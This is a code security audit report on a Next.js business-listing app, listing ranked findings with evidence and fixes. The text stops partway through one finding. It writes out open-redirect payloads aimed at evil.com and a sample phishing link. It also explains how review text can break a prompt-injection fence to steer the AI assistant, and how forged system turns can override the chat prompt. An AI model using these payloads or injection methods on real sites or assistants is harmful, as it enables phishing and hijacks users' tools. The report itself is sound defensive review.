# T1 findings: app/, middleware, instrumentation

Status: review complete (read-only, no source edited). Commit `cfb4b8e6`, worktree branch `friday/audit-app-routes-actions-middleware-and-6124`.
Method: 10 parallel read-only reviewers (parts API, ACTA, ACTB, DATA, PUB, DASH, REV, PROF, LOC, CHAT), each reading every line of its files and tracing callers and lib/ helpers read-only. The T1 lead re-read the code behind every high finding, T1-ACTA-1 and the four T1-XT leads. Nothing was run against a live system or reproduced in a browser: every finding comes from code reading unless it says otherwise.
Not touched: progress.md, roadmap.html, docs/status.md (owned by the Captain; journal this checkpoint there).

## Ranked summary

Counts cover the part findings plus T1-XT-1, T1-XT-2, T1-XT-4 to T1-XT-7; T1-XT-3 duplicates T1-ACTB-2 and is not counted twice. Every critical/high/medium block has File, Evidence, Impact and Fix. 39 low/info blocks bundle several small items as compact lists, so they omit one or more of those labels. Duplicates are listed once in the ranking and cross-referenced below.

| Severity | Count |
| -------- | ----: |
| critical |     0 |
| high     |     4 |
| medium   |    48 |
| low      |    79 |
| info     |    24 |

### Top 15 by reach and likelihood

|   # | ID                   | Sev    | Why it ranks here                                                                                                                                                                                                                                                                                  |
| --: | -------------------- | ------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
|   1 | T1-PROF-1            | high   | Any hours save turns synced holiday closures into "open 09:00–17:00" on the live Google listing. Silent and customer-facing. Lead check: `hours-helpers.ts:76` reads only `isClosed`; sync stores Google's `closed` unmapped (`lib/inngest/functions/sync-locations.ts:544`).                      |
|   2 | T1-REV-1             | high   | Bulk "Publish drafts" marks reviews replied when nothing was posted (brief drafts always; all drafts when the Google token is dead). Lead check: `batch-publish-dialog.tsx:80-82` derives published ids as "not failed"; `app/actions/reviews.ts:300-305` returns `published:0, failed:[]`.        |
|   3 | T1-LOC-1             | high   | Plan limit bypass: paused (over-limit) locations are blocked only by the layout UI. Lead check: no `pausedAt` check in `lib/safe-action.ts` or any `app/actions/**`; only Inngest sync jobs honour it.                                                                                             |
|   4 | T1-CHAT-1            | medium | The same approved Google write (post/reply) can run twice after a reload or in two tabs.                                                                                                                                                                                                           |
|   5 | T1-ACTB-3            | medium | Double submit publishes two Google posts or uploads two photos (no idempotency key).                                                                                                                                                                                                               |
|   6 | T1-XT-1              | medium | Open redirect after login: `/.//evil.com` passes `sanitizeInternalPath` and becomes `//evil.com`.                                                                                                                                                                                                  |
|   7 | T1-ACTA-1            | medium | Unexpected DB errors return raw SQL text and bound params to the browser from every safe action. Kept medium, not high: the SQL and params come from the caller's own request, but they expose schema and internal values. Raise it if T3 finds a query that binds another tenant's data.          |
|   8 | T1-API-2             | medium | Google Places and Gemini keys travel in URL query strings that tracing records (SigNoz). Rotate both keys after the fix.                                                                                                                                                                           |
|   9 | T1-API-1             | medium | The `ar` category sync overwrites English category names for every tenant.                                                                                                                                                                                                                         |
|  10 | T1-PROF-3            | high   | The attributes editor hides a row as soon as it is edited (menu-link URL input unmounts after one keystroke). Ranked lower than its severity because it is a UI flow break with no data damage. Lead check: `group-filters.ts:48-58` filters on `getCurrentValue`, which returns the pending edit. |
|  11 | T1-ACTB-2 / T1-XT-3  | medium | Monthly AI/post quotas are check-then-act, so parallel requests exceed the plan.                                                                                                                                                                                                                   |
|  12 | T1-API-3             | medium | Signed-in chat takes an unbounded client transcript (with `system` role) and `pageContext` on a new chat, so token cost is uncapped.                                                                                                                                                               |
|  13 | T1-API-4             | medium | Public widget chat and Places have per-IP limits only, with no global or daily budget; the `x-real-ip` source may be spoofable.                                                                                                                                                                    |
|  14 | T1-DATA-1 = T1-LOC-2 | medium | Overview calls Google for any location UUID before the ownership check, spending another tenant's token and quota. No data is returned.                                                                                                                                                            |
|  15 | T1-ACTA-4            | medium | Account deletion is not atomic: Stripe is cancelled and tokens revoked before the DB delete, so a failure leaves a half-deleted user.                                                                                                                                                              |

The other mediums, in no further order:

- **Security and abuse:** T1-ACTA-2, T1-ACTA-3, T1-API-5, T1-CHAT-2, T1-XT-2.
- **Billing:** T1-ACTA-5.
- **Production stability:** T1-ACTA-6 = T1-DASH-5, T1-DASH-1, T1-DASH-4, T1-LOC-3, T1-LOC-4, T1-DATA-2.
- **Data quality:** T1-ACTB-1, T1-ACTB-4, T1-ACTB-5, T1-API-1.
- **Core-flow UX:** T1-PROF-2, T1-PROF-4, T1-PROF-5, T1-PROF-6, T1-REV-2, T1-REV-3, T1-REV-4, T1-CHAT-3, T1-CHAT-4, T1-DATA-3, T1-DASH-3.
- **Wrong support address:** T1-DATA-4 = T1-DASH-2.
- **Public claims not true or not sourced:** T1-PUB-1 to T1-PUB-5.

### Duplicates (same defect found by two parts; fix once)

- T1-DATA-1 = T1-LOC-2: overview performance fetch before ownership.
- T1-DATA-4 = T1-DASH-2: support@nnh.ai instead of support@nnh.ae.
- T1-ACTA-6 = T1-DASH-5: owner health runs `npx tsc`/ESLint in production.
- T1-DATA-8 = the LOC low about a non-UUID `?suggestion=` crashing Posts.
- T1-ACTA-9 and T1-API-4 share the `X-Real-IP` trust question.
- T1-XT-3 = T1-ACTB-2.

## Cross-thread leads from the Captain (verified by the T1 lead)

#### T1-XT-1 · medium · Open redirect after password sign-in via `/.//host` or `/%2e//host`

- File: lib/auth/redirect-utils.ts:10-31 (root cause, T3-46); exposed at components/auth/login-form/sign-in-form.tsx:62 `router.push(postLoginPath)` (T2), where `postLoginPath = buildPostLoginPath(...)` (components/auth/login-form.tsx:26).
- Evidence: the guard rejects only a literal leading `//`; `new URL()` then normalises the dot segment. Run locally: `new URL("/.//evil.com","https://nnh.local").pathname` → `//evil.com`, and `/%2e//evil.com` → `//evil.com`. `router.push("//evil.com")` is a protocol-relative URL, so the browser goes to evil.com.
- In app/ (my slice) the server redirects are safe: `app/auth/supabase/route.ts:24` and `app/auth/callback/route.ts:112` prefix `${baseUrl}`, giving `https://nnh.ae//evil.com`, a same-host path.
- Impact: a phishing link `https://nnh.ae/login?next=/.//evil.com` sends the user to an attacker page right after a real login.
- Fix: in `sanitizeInternalPath`, re-check the normalised result: reject when `url.pathname.startsWith("//")` or when the pathname contains `\`. Add a unit test with `/.//x`, `/%2e//x` and `/./\x`.
- Confidence: confirmed (URL normalisation run in Node; the client navigation was not run in a browser).

#### T1-XT-2 · medium · Batch reply generation accepts an unlimited number of review ids

- File: app/actions/reviews.ts:731-737 (`triggerBatchReplySchema`: `.array(...).min(1)`, no `.max()`), used at :745-790.
- Evidence: `publishReplyDraftsSchema` caps at 50 (:241), but the batch-generate schema does not, and `validateReviewBatchSelection` (lib/reviews/review-batch-validation.ts) has no cap. One call can queue AI generation for every review of a location. Whether each AI call is charged to a quota inside the Inngest job was not traced (lib/, T3).
- Impact: one click or crafted call can trigger thousands of AI generations, costing money and possibly exceeding plan limits.
- Fix: add `.max(50)` (match the publish cap) and assert the AI quota for the whole batch before `triggerEvent`.
- Confidence: confirmed for the missing cap; quota impact needs verification in `lib/inngest`.

#### T1-XT-3 · medium · Posts quota race. Same as T1-ACTB-2 (see that block).

#### T1-XT-4 · info · Public chat schema accepts `system`/`assistant` roles. Refuted as an injection path.

- File: app/api/chat/public/route.ts:87-99.
- Evidence: only the last message is used and it must be `role === "user"` (:258-266); the model history is reloaded from the DB and filtered to user/assistant (:198-208, :339). Client-sent system messages never reach the model.
- Fix (hygiene): narrow the enum to `["user","assistant"]` and lower `.max(200)`.
- The signed-in route `/api/chat` is different: see T1-API-3.
- Confidence: confirmed.

#### T1-XT-5 · medium · Assistant "draft review reply" action sends a missing i18n key to the AI (from T2-001)

- File: app/(dashboard)/dashboard/locations/[id]/assistant/…/assistant-client.tsx:215 (`tAgent("prompt_draft_review_reply", {...})`)
- Evidence: `grep -c '"prompt_draft_review_reply"'` returns 0 in both messages/en.json and messages/ar.json. Only `prompt_draft_replies` (plural, en.json:2406) exists.
- Impact: next-intl returns the key path instead of a sentence and logs an error. The chat prompt for drafting one review's reply becomes the raw key, so that action is broken in both languages.
- Fix: add `agent.prompt_draft_review_reply` with `{reviewId}`/`{reviewerName}` placeholders to en.json and ar.json, and add a missing-key check to CI (`pnpm i18n:audit`, which currently fails to run).
- Confidence: confirmed (keys grepped).

#### T1-XT-6 · medium · robots.txt blocks `/_next/`, so Google cannot fetch the site's CSS and JS (from T2-082)

- File: app/robots.ts:12
- Evidence: the `disallow` array contains `"/_next/"`. Next.js serves every script, stylesheet and `next/font` file under `/_next/static/`.
- Impact: Googlebot renders public pages without their assets, which can hurt mobile-friendliness, rendering and ranking of the marketing site. Related to T1-API-11 (trailing-slash disallows that miss the real private URLs).
- Fix: remove `"/_next/"` from the disallow list. If needed, disallow only `/_next/data/`. Fix T1-API-11 in the same change.
- Confidence: confirmed in code. The live effect was not checked with Search Console's URL inspection.

#### T1-XT-7 · low · Root layout ships the whole message catalogue to every client (from T2)

- File: app/layout.tsx:112 (`const messages = await getMessages()`), :159 (`<NextIntlClientProvider locale={locale} messages={messages}>`)
- Evidence: all namespaces are passed to the client provider on every page, public pages included.
- Impact: a larger HTML/RSC payload and hydration cost on every request. It matters most for first-visit marketing pages on mobile.
- Fix: pass only the namespaces client components need (`pick(messages, [...])`) per layout, and keep server components on `getTranslations`.
- Confidence: confirmed in code; payload size not measured.

T2-084 (fake onboarding ✓ steps in app/onboarding/\_components/handle-sync-complete.ts) = T1-DATA-5. T2 confirms no support@nnh.ai exists in components/messages/content/public, so the wrong address lives only in app/ (T1-DATA-4 = T1-DASH-2).

## Cross-reference with T3 (t3-lib.md)

T1-LOC-1 = T3-67 · T1-PROF-1 = T3-68 · T1-API-2 = T3-69 (Places key in URL) · T1-ACTA-1 = T3-04 · T1-ACTB-2 = T1-XT-3 = T3-28/T3-34 · T1-XT-1 = T3-46 = T2-054 · T1-XT-2 = T3-22 · T1-XT-4 = T3-48 (refuted on the app side as an injection path; schema narrowing is hygiene).

With T4 (t4-data-config.md): T1-API-1 = T4-30 (fix: composite key `(name, language_code)`) · T1-DATA-2 = T4-31 (fix: daily batched purge of expired rows).

## Findings that live outside app/ (for the owning worker)

- **lib/ (T3):**
  - T1-LOC-1: `verifyLocationOwnership` in `lib/safe-action.ts` ignores `paused_at`.
  - T1-ACTA-1: `lib/safe-action.ts:376-377` returns raw `DrizzleQueryError` text.
  - T1-PROF-1 root cause: `lib/inngest/functions/sync-locations.ts:544` stores Google's `closed` unmapped.
  - T1-API-2: tracing records URLs that carry API keys.
  - T1-ACTB-2: the quota check-then-act in `lib/billing-gate.ts`.
  - T1-XT-1: `lib/auth/redirect-utils.ts`.
- **drizzle/ (T4):**
  - T1-API-1: the category table is keyed on name only.
  - T1-DATA-2: the performance cache has no retention.
- **components/ and messages/ (T2):**
  - T1-XT-1: client navigation in `sign-in-form.tsx`.
  - support@nnh.ai instead of nnh.ae (T1-DATA-4, T1-DASH-2).
  - Hardcoded strings, noted per part.

## Coverage

- Expected: 617 files (`find app -type f` plus middleware.ts and the 3 instrumentation files, at cfb4b8e6).
- Check: each file must appear in the 'Files reviewed' section of the part that owns it. A reported line count must match `wc -l` to within 1.
- Result: 617 of 617 pass, 0 issues.
- Match strength: 384 files by full path, 160 by part-relative path, and 73 (reviews folder, compact list) by basename. Basenames in that folder are unique, and all 73 reported line counts match.
- Reconciled: the PUB reviewer said 72 files and the LOC reviewer said 80, but the per-part check finds every file in its own part (PUB 73, LOC 80).
- The canonical list of every file (path, lines, part) is at the end.

## Could not verify (consolidated)

Process limits:

- Nothing was run: no dev server, no browser, no live DB or provider.
- The highs and races are confirmed by code tracing only, not reproduced.
- The REV and LOC reviewers were cut off by a usage limit and resumed from their saved context; both re-confirmed full reads.
- `pnpm i18n:audit` failed (`ERR_MODULE_NOT_FOUND` via tsx), so i18n checks used manual key lookups.

- [API] Whether the Railway edge overwrites a client-supplied `X-Real-IP` (decides how bad T1-API-4 is). Needs a live request.
- [API] Whether `SIGNOZ_INGESTION_KEY` and `INNGEST_SIGNING_KEY` are set in production (env not readable from here).
- [API] The exact Drizzle 0.45 error message format for T1-API-7, and how `manualPlanUntil` grants are applied for T1-API-10 (lib/billing-gate.ts not traced).
- [API] Whether Places Details with `reviews`/`opening_hours` fields bills at the Atmosphere/Contact SKU (cost estimate in T1-API-4 is approximate).
- [API] Nothing was run (no tests, no live requests); every finding comes from reading the code.
- [ACTA] Supabase project auth settings: "Confirm email", "Secure password change / reauthentication", and email rate limits. These decide the final severity of T1-ACTA-2, T1-ACTA-3 and T1-ACTA-7. They need dashboard access.
- [ACTA] Whether Railway overwrites a client-supplied `X-Real-IP` (T1-ACTA-9). This needs a live request.
- [ACTA] Full FK `ON DELETE` coverage for the `profiles` → `google_accounts` → `locations` tree. The multi-line `.references(..., { onDelete })` in lib/db/schema.ts was not traced table by table. If any FK lacks cascade, `deleteAccountForUser` fails mid-way (T1-ACTA-4).
- [ACTA] Whether the Stripe webhook links a second Stripe customer to the profile via `metadata.profileId` (T1-ACTA-5).
- [ACTA] Scope of the `app/sync.all` handler when called with the owner's `userId` from `fixDataIntegrityAction` (T1-ACTA-14).
- [ACTA] Supabase Storage RLS on the `avatars` bucket (account-profile upload/remove run with the user's JWT).
- [ACTB] Whether lib/inngest functions triggered here (`app/sync.location_kb` with `forceRegenerate`, batch reply) re-check ownership/quota beyond batch-reply's reply quota — out of scope files.
- [ACTB] Whether `getPerformanceComparison(..., { forceRefresh: true })` (insights.ts:166-173, 241-248) bypasses a server-side cache and calls Google each time; client-controlled `forceRefresh` could then burn Performance API quota. Needs reading lib/google/performance-service.ts.
- [ACTB] How the reply prompt weights `source: "auto"` KB entries (T1-ACTB-4 severity depends on it).
- [ACTB] `checkSyncStatus` `media_count` reads `metadata->>'logoUrl'` while uploads write the `locations.logo_url` column (media.ts:166-174) — the count may under-report; needs a DB check of where sync stores logo/cover.
- [ACTB] No runtime reproduction of the races (T1-ACTB-2/3/12/13); they are confirmed from code paths only.
- [DATA] Real row counts in `location_performance_cache` (T1-DATA-2): no live DB query was run.
- [DATA] Whether a Stripe trial exists (T1-DATA-7): checkout/price config was not inspected beyond lib/config and lib/billing/subscription-sync.ts.
- [DATA] The OAuth callback route (`/auth/callback`: state signature and nonce comparison) is outside this part. Only the initiation side (`signInWithGoogleAction`) was traced.
- [DATA] RLS policies on `profiles`/`google_accounts` for the browser-client reads in use-onboarding-guard.ts were not inspected (they are reads of the user's own rows).
- [DATA] Nothing was reproduced in a running app; all findings come from reading the code and tracing callers.
- [PUB] Competitor claims (T1-PUB-4): I did not open each vendor's current pricing and feature pages. One web search on BrightLocal AI replies was inconclusive.
- [PUB] Whether "Most Popular" (T1-PUB-3) and "Gulf dialects" (faq g1_a4) are backed by data: owner question.
- [PUB] The AES-256 token-at-rest claim (faq g2_a4): lib/crypto/token-cipher.ts exists, but I did not trace that every token write uses it (the lib/actions parts should cover this).
- [PUB] The status-page hydration mismatch (T1-PUB-8) and the pricing TTFB cost (T1-PUB-9) come from reading the code; I did not reproduce them in a browser or measure them.
- [PUB] components/auth/_ forms, components/marketing/hero-v2/venue-check.tsx and app/api/places/_ are outside this part. I only traced them far enough to confirm redirect sanitizing and that rate limiting exists.
- [PUB] Legal text accuracy (T1-PUB-15): an owner or legal review.
- [DASH] T1-DASH-1: not reproduced in a browser. Conclusion rests on reading middleware.ts:154-236 and layout.tsx:39-50.
- [DASH] T1-DASH-5: whether the production Railway image contains TypeScript, ESLint and the sources (this decides between heavy CPU work and false "fail" results). Root cause is in app/actions/owner/owner-health.ts (other part).
- [DASH] T1-DASH-4: Google Business Performance API quota numbers for the project. Not measured.
- [DASH] Whether RLS on `profiles` lets the browser client select the `stripe_*` columns read in settings-client.tsx:118-124. If not, the billing section silently shows "free".
- [DASH] Whether an expired manual plan grant resets `subscription_tier` (lib/billing/manual-plan-expiry.ts, other part). This decides whether settings shows a stale paid plan.
- [DASH] `text-ui-2` contrast in no-results-card.tsx: needs a visual check.
- [DASH] Internals of components outside this part (Header, DashboardFooter, LocationSelectorWrapper, EmptyLocationsState) were read only as far as each finding needed.
- [REV] No live run: T1-REV-1, T1-REV-3 and T1-REV-4 are confirmed from code only.
- [REV] The T1-REV-11 message contents depend on lib/safe-action.ts:388-416 (another part's scope).
- [REV] Whether a `review_drafts` row is closed when a brief draft is posted through the single-reply dialog (lib/reviews/execute-post-reply).
- [REV] Offset pagination has no unique tiebreaker (app/data/reviews.ts:56-77), so rows with the same `reviewDate` may be duplicated or skipped across pages; not tested against real data.
- [PROF] T1-PROF-1 end to end: did not query the production DB to show a stored special-hours row with Google's `closed: true` (kept the audit read-only on code). Code paths and the dual-format handling in `location-patch.ts:77` are the evidence.
- [PROF] T1-PROF-3 / T1-PROF-5 were not reproduced in a running app (no dev server started); confirmed by reading the render/filter logic.
- [PROF] `pnpm i18n:audit` failed to run (`ERR_MODULE_NOT_FOUND` via tsx); used a small script to check literal keys instead. Dynamic template keys (`t(\`sections.${key}\`)`, `t(gap.why)`, `suggestion_reason.attribute.\*`) were only spot-checked.
- [PROF] `searchCategoriesAction` is a `createPublicAction` (app/actions/search.ts:25) used by the category picker; rate limiting/cost of that public action belongs to the actions audit and was not traced.
- [PROF] `components/locations/media-uploader.tsx` (branding uploader) internals beyond the action call and `router.refresh()` were not reviewed (outside the folder).
- [LOC] Whether Next.js 16 actually executes the child page's server code when the layout renders the paused card instead of `children` (T1-LOC-1 second half) — needs a live request with logging.
- [LOC] Live hydration warnings (T1-LOC-9) and Posts crash on bad `?suggestion=` (T1-LOC-7) were not reproduced in a browser; derived from code and DB schema.
- [LOC] Quota TOCTOU in `publishPost` / AI writes (T1-LOC-15) and Google project quota impact (T1-LOC-3) belong to app/actions and lib/google; not load-tested.
- [LOC] `next.config` remotePatterns for `next/image` with Google cover/logo hosts (cover-banner.tsx, image-picker.tsx library images) not checked.
- [CHAT] Whether `/api/chat` trusts the client-sent `messages` array (the transport sends the full client history, `use-chat-management.ts:211-220`); forged assistant/tool messages would be a server-side issue — belongs to the API part.
- [CHAT] Whether `/api/chat` aborts model/tool work when the client disconnects (affects T1-CHAT-4 cost impact).
- [CHAT] Whether the assistant message with tool calls is already persisted when the user approves (affects how often `markToolCallResolvedAction` silently no-ops, T1-CHAT-1).
- [CHAT] Live reproduction of T1-CHAT-1/2/3 in the app (read-only audit, app not run).
- [CHAT] `postReply` server-side validation and quota (in `app/actions/reviews*`, other part).

# Part API

# T1 audit — part API (app/api/**, app/auth/**, middleware, instrumentation, top-level app files)

Commit cfb4b8e6. Read-only review.

## API · Findings

#### T1-API-1 · medium · Internal category sync: `ar` sync overwrites English names for every tenant (upsert keyed on `name` only)

- File: app/api/internal/sync-google-categories/route.ts:152-171; lib/db/schema.ts:104-111
- Evidence: `google_categories.name` is the primary key (schema.ts:107: `name: text("name").primaryKey()`), and the upsert is
  ```ts
  .onConflictDoUpdate({ target: googleCategories.name, set: { displayName: sql`excluded.display_name`, updatedAt: new Date() } })
  ```
  Google returns the same `name` (`categories/gcid:…`) for every language. Running the sync with `languageCode: "ar"` after `"en"` replaces each row's `displayName` with the Arabic name while `languageCode` stays `"en"` (not in the `set`). The reader `app/actions/search.ts:36-44` filters `eq(languageCode, …)`, so English search then returns Arabic names, and Arabic search returns nothing (no row ever has `language_code = 'ar'`).
- Impact: The category picker for all tenants gets corrupted the first time someone syncs Arabic. The route even allows `ar` explicitly (`ALLOWED_LANGUAGE_CODES = new Set(["en", "ar"])`).
- Fix: Make the key `(name, language_code)` (composite PK or unique index + migration) and use it as the conflict target, or reject `ar` until the schema supports it.
- Confidence: confirmed (code path); not run against the DB.

#### T1-API-2 · medium · Google Places and Gemini API keys are exported to SigNoz in trace attributes

- File: instrumentation-node.ts:43-48; app/api/places/venue-check/route.ts:57-62; app/api/places/business-autocomplete/route.ts:31-46; app/api/health/route.ts:166-168
- Evidence: `getNodeAutoInstrumentations({...})` turns on the undici (fetch) instrumentation by default. In the installed `@opentelemetry/instrumentation-undici@0.22.0` (`build/src/undici.js:177-179`) every outgoing request records `url.full: requestUrl.toString()` and `url.query: requestUrl.search`, with no redaction. The places routes send `?key=<GOOGLE_PLACES_API_KEY>` (`url.searchParams.set("key", key)`), and health sends `models?key=${process.env.GEMINI_API_KEY}`.
- Impact: Paid API keys are stored in plain text in a third-party trace store (SigNoz cloud) and visible to anyone with SigNoz access. Anyone who gets those traces can run up the Places bill.
- Fix: Pass `"@opentelemetry/instrumentation-undici": { requestHook: (span) => span.setAttribute("url.full", <url without key>) }` (or `ignoreRequestHook` for googleapis hosts), and/or send keys as the `X-Goog-Api-Key` header instead of a query param. Rotate both keys after the fix.
- Confidence: confirmed in the library code. Needs verification that `SIGNOZ_INGESTION_KEY` is set in production (if it isn't, exports fail and nothing leaks, see T1-API-14).

#### T1-API-3 · medium · Authenticated chat: unbounded, client-controlled transcript (incl. `system` role) and `pageContext` go into the model

- File: app/api/chat/route.ts:937-944, 1108-1207, 1306-1316; lib/chat/chat-request-messages.ts:30-38, 63-70
- Evidence: The body is `await req.json()` cast to `ChatRequestBody`, with no Zod schema and no size limit. When the chat has no stored history (every new chat), `buildModelMessagesForChatRequest` returns `convertIncomingToModelMessages(params.incomingMessages)`, which keeps every message with its client-given role, `system` included (`role: message.role`). `pageContext.data` for rankings/locations/posts is inserted into the system prompt as `JSON.stringify(pageContext.data, null, 2)` with no cap. Quota is counted per answered request (`assertQuota(user.id, "chatMessagesPerMonth")`, `trackAIUsage` in onFinish), not per token.
- Impact: One request can carry a huge transcript or `pageContext` (thousands of messages, MBs of JSON) and costs one quota message, so a free user can burn a lot of Claude tokens per request (30 req/min rate limit). A forged `system`/`assistant` turn can override the server's system prompt for that user's own chat. Tools still check ownership, so this does not cross tenants.
- Fix: Validate the body with Zod: `messages` max ~50 items, roles `user|assistant` only, text max ~4k chars, `pageContext.data` capped by serialized size (e.g. 20 KB), `activeTab` as an enum. Reject oversize requests with 413. Better: only trust the last user message, the way `/api/chat/public` already does.
- Confidence: confirmed.

#### T1-API-4 · medium · Public paid endpoints (widget chat, Places) have per-IP limits only: no global or daily budget, and the IP source may be spoofable

- File: app/api/chat/public/route.ts:235-241; app/api/places/venue-check/route.ts:133-135; app/api/places/business-autocomplete/route.ts:9-13; lib/rate-limit.ts:290-301
- Evidence: Widget: `applyRateLimit(ipHash, "widget")` allows 15 Claude calls/min per IP (21,600/day per IP). Venue check: `"strict"` allows 10/min per IP, and each check is up to 5 Places calls (Details with reviews/atmosphere fields + Nearby Search + `TOP_COUNT = 3` Details). The cache is keyed by placeId, so different placeIds always miss. Autocomplete: `"public"` allows 100/min per IP with no `sessiontoken`, so each call is billed as a separate request, not session pricing. `getClientIp` trusts `x-real-ip` first ("prefer x-real-ip"). If the Railway edge passes a client-supplied `X-Real-IP` through, every request gets a fresh rate-limit bucket. There is no captcha or global cap on any of them.
- Impact: Anyone can run up Anthropic and Google Places costs with a few IPs, or with unlimited "IPs" if `X-Real-IP` is spoofable.
- Fix: Add a global daily budget per endpoint (Redis counter, e.g. N widget turns/day and M venue checks/day) and fail closed when it is exceeded. Add a Places `sessiontoken` to autocomplete (and pass it to the Details call). Confirm Railway overwrites `X-Real-IP`; if not, use only the proxy-appended rightmost XFF entry. Consider Turnstile on venue-check.
- Confidence: per-IP-only limits confirmed. Spoofability of `X-Real-IP` needs verification (send `X-Real-IP: 1.2.3.4` to production and check whether the 429 bucket changes).

#### T1-API-5 · medium · `/api/health?detailed=true` is public and unthrottled, fans out to 6 backends and returns raw error text

- File: app/api/health/route.ts:9-22, 35-43, 104-113, 126; lib/supabase/middleware.ts:128 (auth bypass)
- Evidence: Any anonymous GET with `detailed=true` runs `Promise.all([checkSupabase(), checkSupabaseAuth(), checkGeminiAI(), checkGoogleBusinessAPI(), checkInngest(), checkStorageService()])`. That includes a service-role DB query and a storage bucket list with the service-role key. It returns `message: error.message` from Supabase or fetch errors. There is no rate limit. Nothing in the repo calls `detailed=true`: railway.toml, `components/layout/system-status.tsx:19` and `app/actions/owner/diagnostics.ts:1292` all use the plain form, and the status page uses `getHealthStatusAction`.
- Impact: Free amplification (1 request → 6 outbound calls, including a DB round trip), Gemini quota use, and leaked internal error strings and service latency to anyone.
- Fix: Delete the detailed branch (it has no caller), or put it behind the owner check or `INTERNAL_API_KEY`.
- Confidence: confirmed.

#### T1-API-6 · low · Widget chat history is readable/writable by anyone holding the sessionId; IDs come from `Math.random`

- File: app/api/chat/public/route.ts:136-151, 417-451; hooks/use-widget-chat.ts:61-77
- Evidence: GET looks up `eq(widgetChatSessions.sessionId, sessionId)` and returns all messages, with no check against `ipHash` or the signed-in `userId`. POST appends to any existing session and links it to the caller's `userId` if it is null. The client generates the id with `Math.random()` (`generateUUID`), which is not a CSPRNG.
- Impact: Low in practice (the id must be obtained or guessed), but signed-in users' support transcripts are bearer-token protected only.
- Fix: Use `crypto.randomUUID()` on the client. On GET, require that `session.userId` is null or equals the caller, and/or that `session.ipHash` matches.
- Confidence: confirmed.

#### T1-API-7 · low · Widget chat 500 response returns raw `error.message`

- File: app/api/chat/public/route.ts:244-248, 402-411
- Evidence: `JSON.parse(rawBody || "null")` runs outside `safeParse`, so invalid JSON throws into the outer catch, which returns `{ error: "Internal server error", message: error instanceof Error ? error.message : … }` with status 500. Drizzle query failures (`getOrCreateSession`, `saveWidgetMessage`) put "Failed query: <SQL> params: …" in `message`.
- Impact: Malformed JSON gets a 500 instead of a 400. DB failures leak SQL and schema to the public.
- Fix: Wrap `JSON.parse` in try/catch and return 400. Return a fixed message on 500.
- Confidence: confirmed (Drizzle message format needs verification for 0.45).

#### T1-API-8 · low · Review text prompt-injection fencing can be broken out of; reviewer name is not fenced

- File: app/api/chat/route.ts:1139-1159
- Evidence: Comments are wrapped as `<untrusted_customer_content>${(r.comment ?? "No comment").slice(0, 150)}…</untrusted_customer_content>` without escaping, so a review containing `</untrusted_customer_content>` closes the fence early. `r.reviewerName` and `r.id` sit outside the fence. All of this comes from the client-sent `pageContext`, not from the DB.
- Impact: A hostile Google reviewer can steer the owner's assistant. Write tools are preview/approval-gated (`requiresConfirmation: true` in lib/ai/tools/reviews.ts, memory.ts, posts.ts), so the risk is misleading drafts, not silent writes.
- Fix: Strip `<`/`>` (or the tag literal) from comment and name before interpolating, and fence the name too. Better: load the reviews server-side by id (owned) instead of trusting `pageContext`.
- Confidence: confirmed.

#### T1-API-9 · low · Stripe webhook: no event-id dedupe, so retries repeat side effects

- File: app/api/webhooks/stripe/route.ts:110-135, 418-443, 540-545
- Evidence: Signature verification is correct (`stripe.webhooks.constructEvent(body, signature, WEBHOOK_SECRET)` on the raw `request.text()`), and the profile writes are idempotent because each sync re-fetches the subscription. But `event.id` is never recorded. A retried or duplicated `checkout.session.completed` sends `app/sync.all` again, and a retried `invoice.payment_failed` sends the "Payment failed" email again. Any thrown error (e.g. `Profile not found…`) makes Stripe retry for up to 3 days.
- Impact: Duplicate emails to customers and duplicate full syncs (Google API quota).
- Fix: Insert `event.id` into a `stripe_events` table with a unique constraint (`ON CONFLICT DO NOTHING`) and return 200 early when it is already there. Or give the Inngest event an idempotency `id: event.id`.
- Confidence: confirmed.

#### T1-API-10 · low · Stripe `subscription.deleted` can wipe a manually granted plan

- File: app/api/webhooks/stripe/route.ts:571-606
- Evidence: The downgrade is skipped only when `profile.stripeSubscriptionId && profile.stripeSubscriptionId !== subscription.id`. A profile with `stripeSubscriptionId = null` (already downgraded, or on a manual owner-granted plan via `manualPlanUntil`) that is found by `stripeCustomerId` is set to `subscriptionTier: "free", paidLocations: 0`. A late or retried deleted event for an old subscription therefore removes a manual grant.
- Impact: A customer with an owner-granted plan loses it without warning.
- Fix: Skip when `profile.stripeSubscriptionId !== subscription.id` (including null), or skip when `manualPlanUntil > now`.
- Confidence: needs verification (how `manualPlanUntil` is granted and read in lib/billing-gate.ts).

#### T1-API-11 · low · robots.txt disallows don't match the real URLs, and private pages are not noindex

- File: app/robots.ts:8-20; app/layout.tsx:60-70
- Evidence: The rules use trailing slashes (`"/login/"`, `"/signup/"`, `"/dashboard/"`, `"/forgot-password/"`, `"/reset-password/"`, `"/onboarding/"`). next.config.mjs has no `trailingSlash`, so the real URLs `/login`, `/signup`, `/dashboard` are not covered. The root layout sets `robots: { index: true, follow: true }`, and only `app/preview/design/**` overrides it with `index: false`. The sitemap host is hardcoded (`"https://nnh.ae/sitemap.xml"`) instead of `SITE_BASE_URL`.
- Impact: Login, signup and reset pages can get indexed and shown in search results.
- Fix: Drop the trailing slashes (`"/login"`, `"/dashboard"`, …; a prefix match covers the subpaths). Add `robots: { index: false }` metadata to the auth pages and the dashboard/onboarding layouts. Use `${SITE_BASE_URL}/sitemap.xml`.
- Confidence: confirmed.

#### T1-API-12 · low · Signed-in users opening an email link to `/auth/supabase` are redirected before the code is exchanged

- File: lib/supabase/middleware.ts:156-157, 229-235; app/auth/supabase/route.ts:17-25
- Evidence: `isAuthRoute = … || path.startsWith("/auth")`. Only `/auth/callback` is exempt from `if (user && isAuthRoute && !isGoogleCallback) redirect("/dashboard")`. `/auth/supabase` is the `emailRedirectTo` for signup confirmation and the OAuth sign-in return (app/actions/auth.ts:193, components/auth/login-form/sign-in-form.tsx:90).
- Impact: A user who already has a session in that browser (e.g. confirming a second account, or re-running Google sign-in) lands on /dashboard, the `code` is never exchanged, and the `next` target is lost.
- Fix: Exempt `/auth/supabase` the same way as `/auth/callback` (e.g. `path.startsWith("/auth/")` → never redirect).
- Confidence: confirmed by reading the code; not reproduced live.

#### T1-API-13 · low · Internal sync with API key borrows an arbitrary customer's Google OAuth token

- File: app/api/internal/sync-google-categories/route.ts:42-47
- Evidence: `const anyAccount = await db.select().from(googleAccounts).limit(1); accessToken = await getValidAccessToken(anyAccount[0]);` This uses whichever tenant's account comes first, with no order, and may refresh and write that tenant's token.
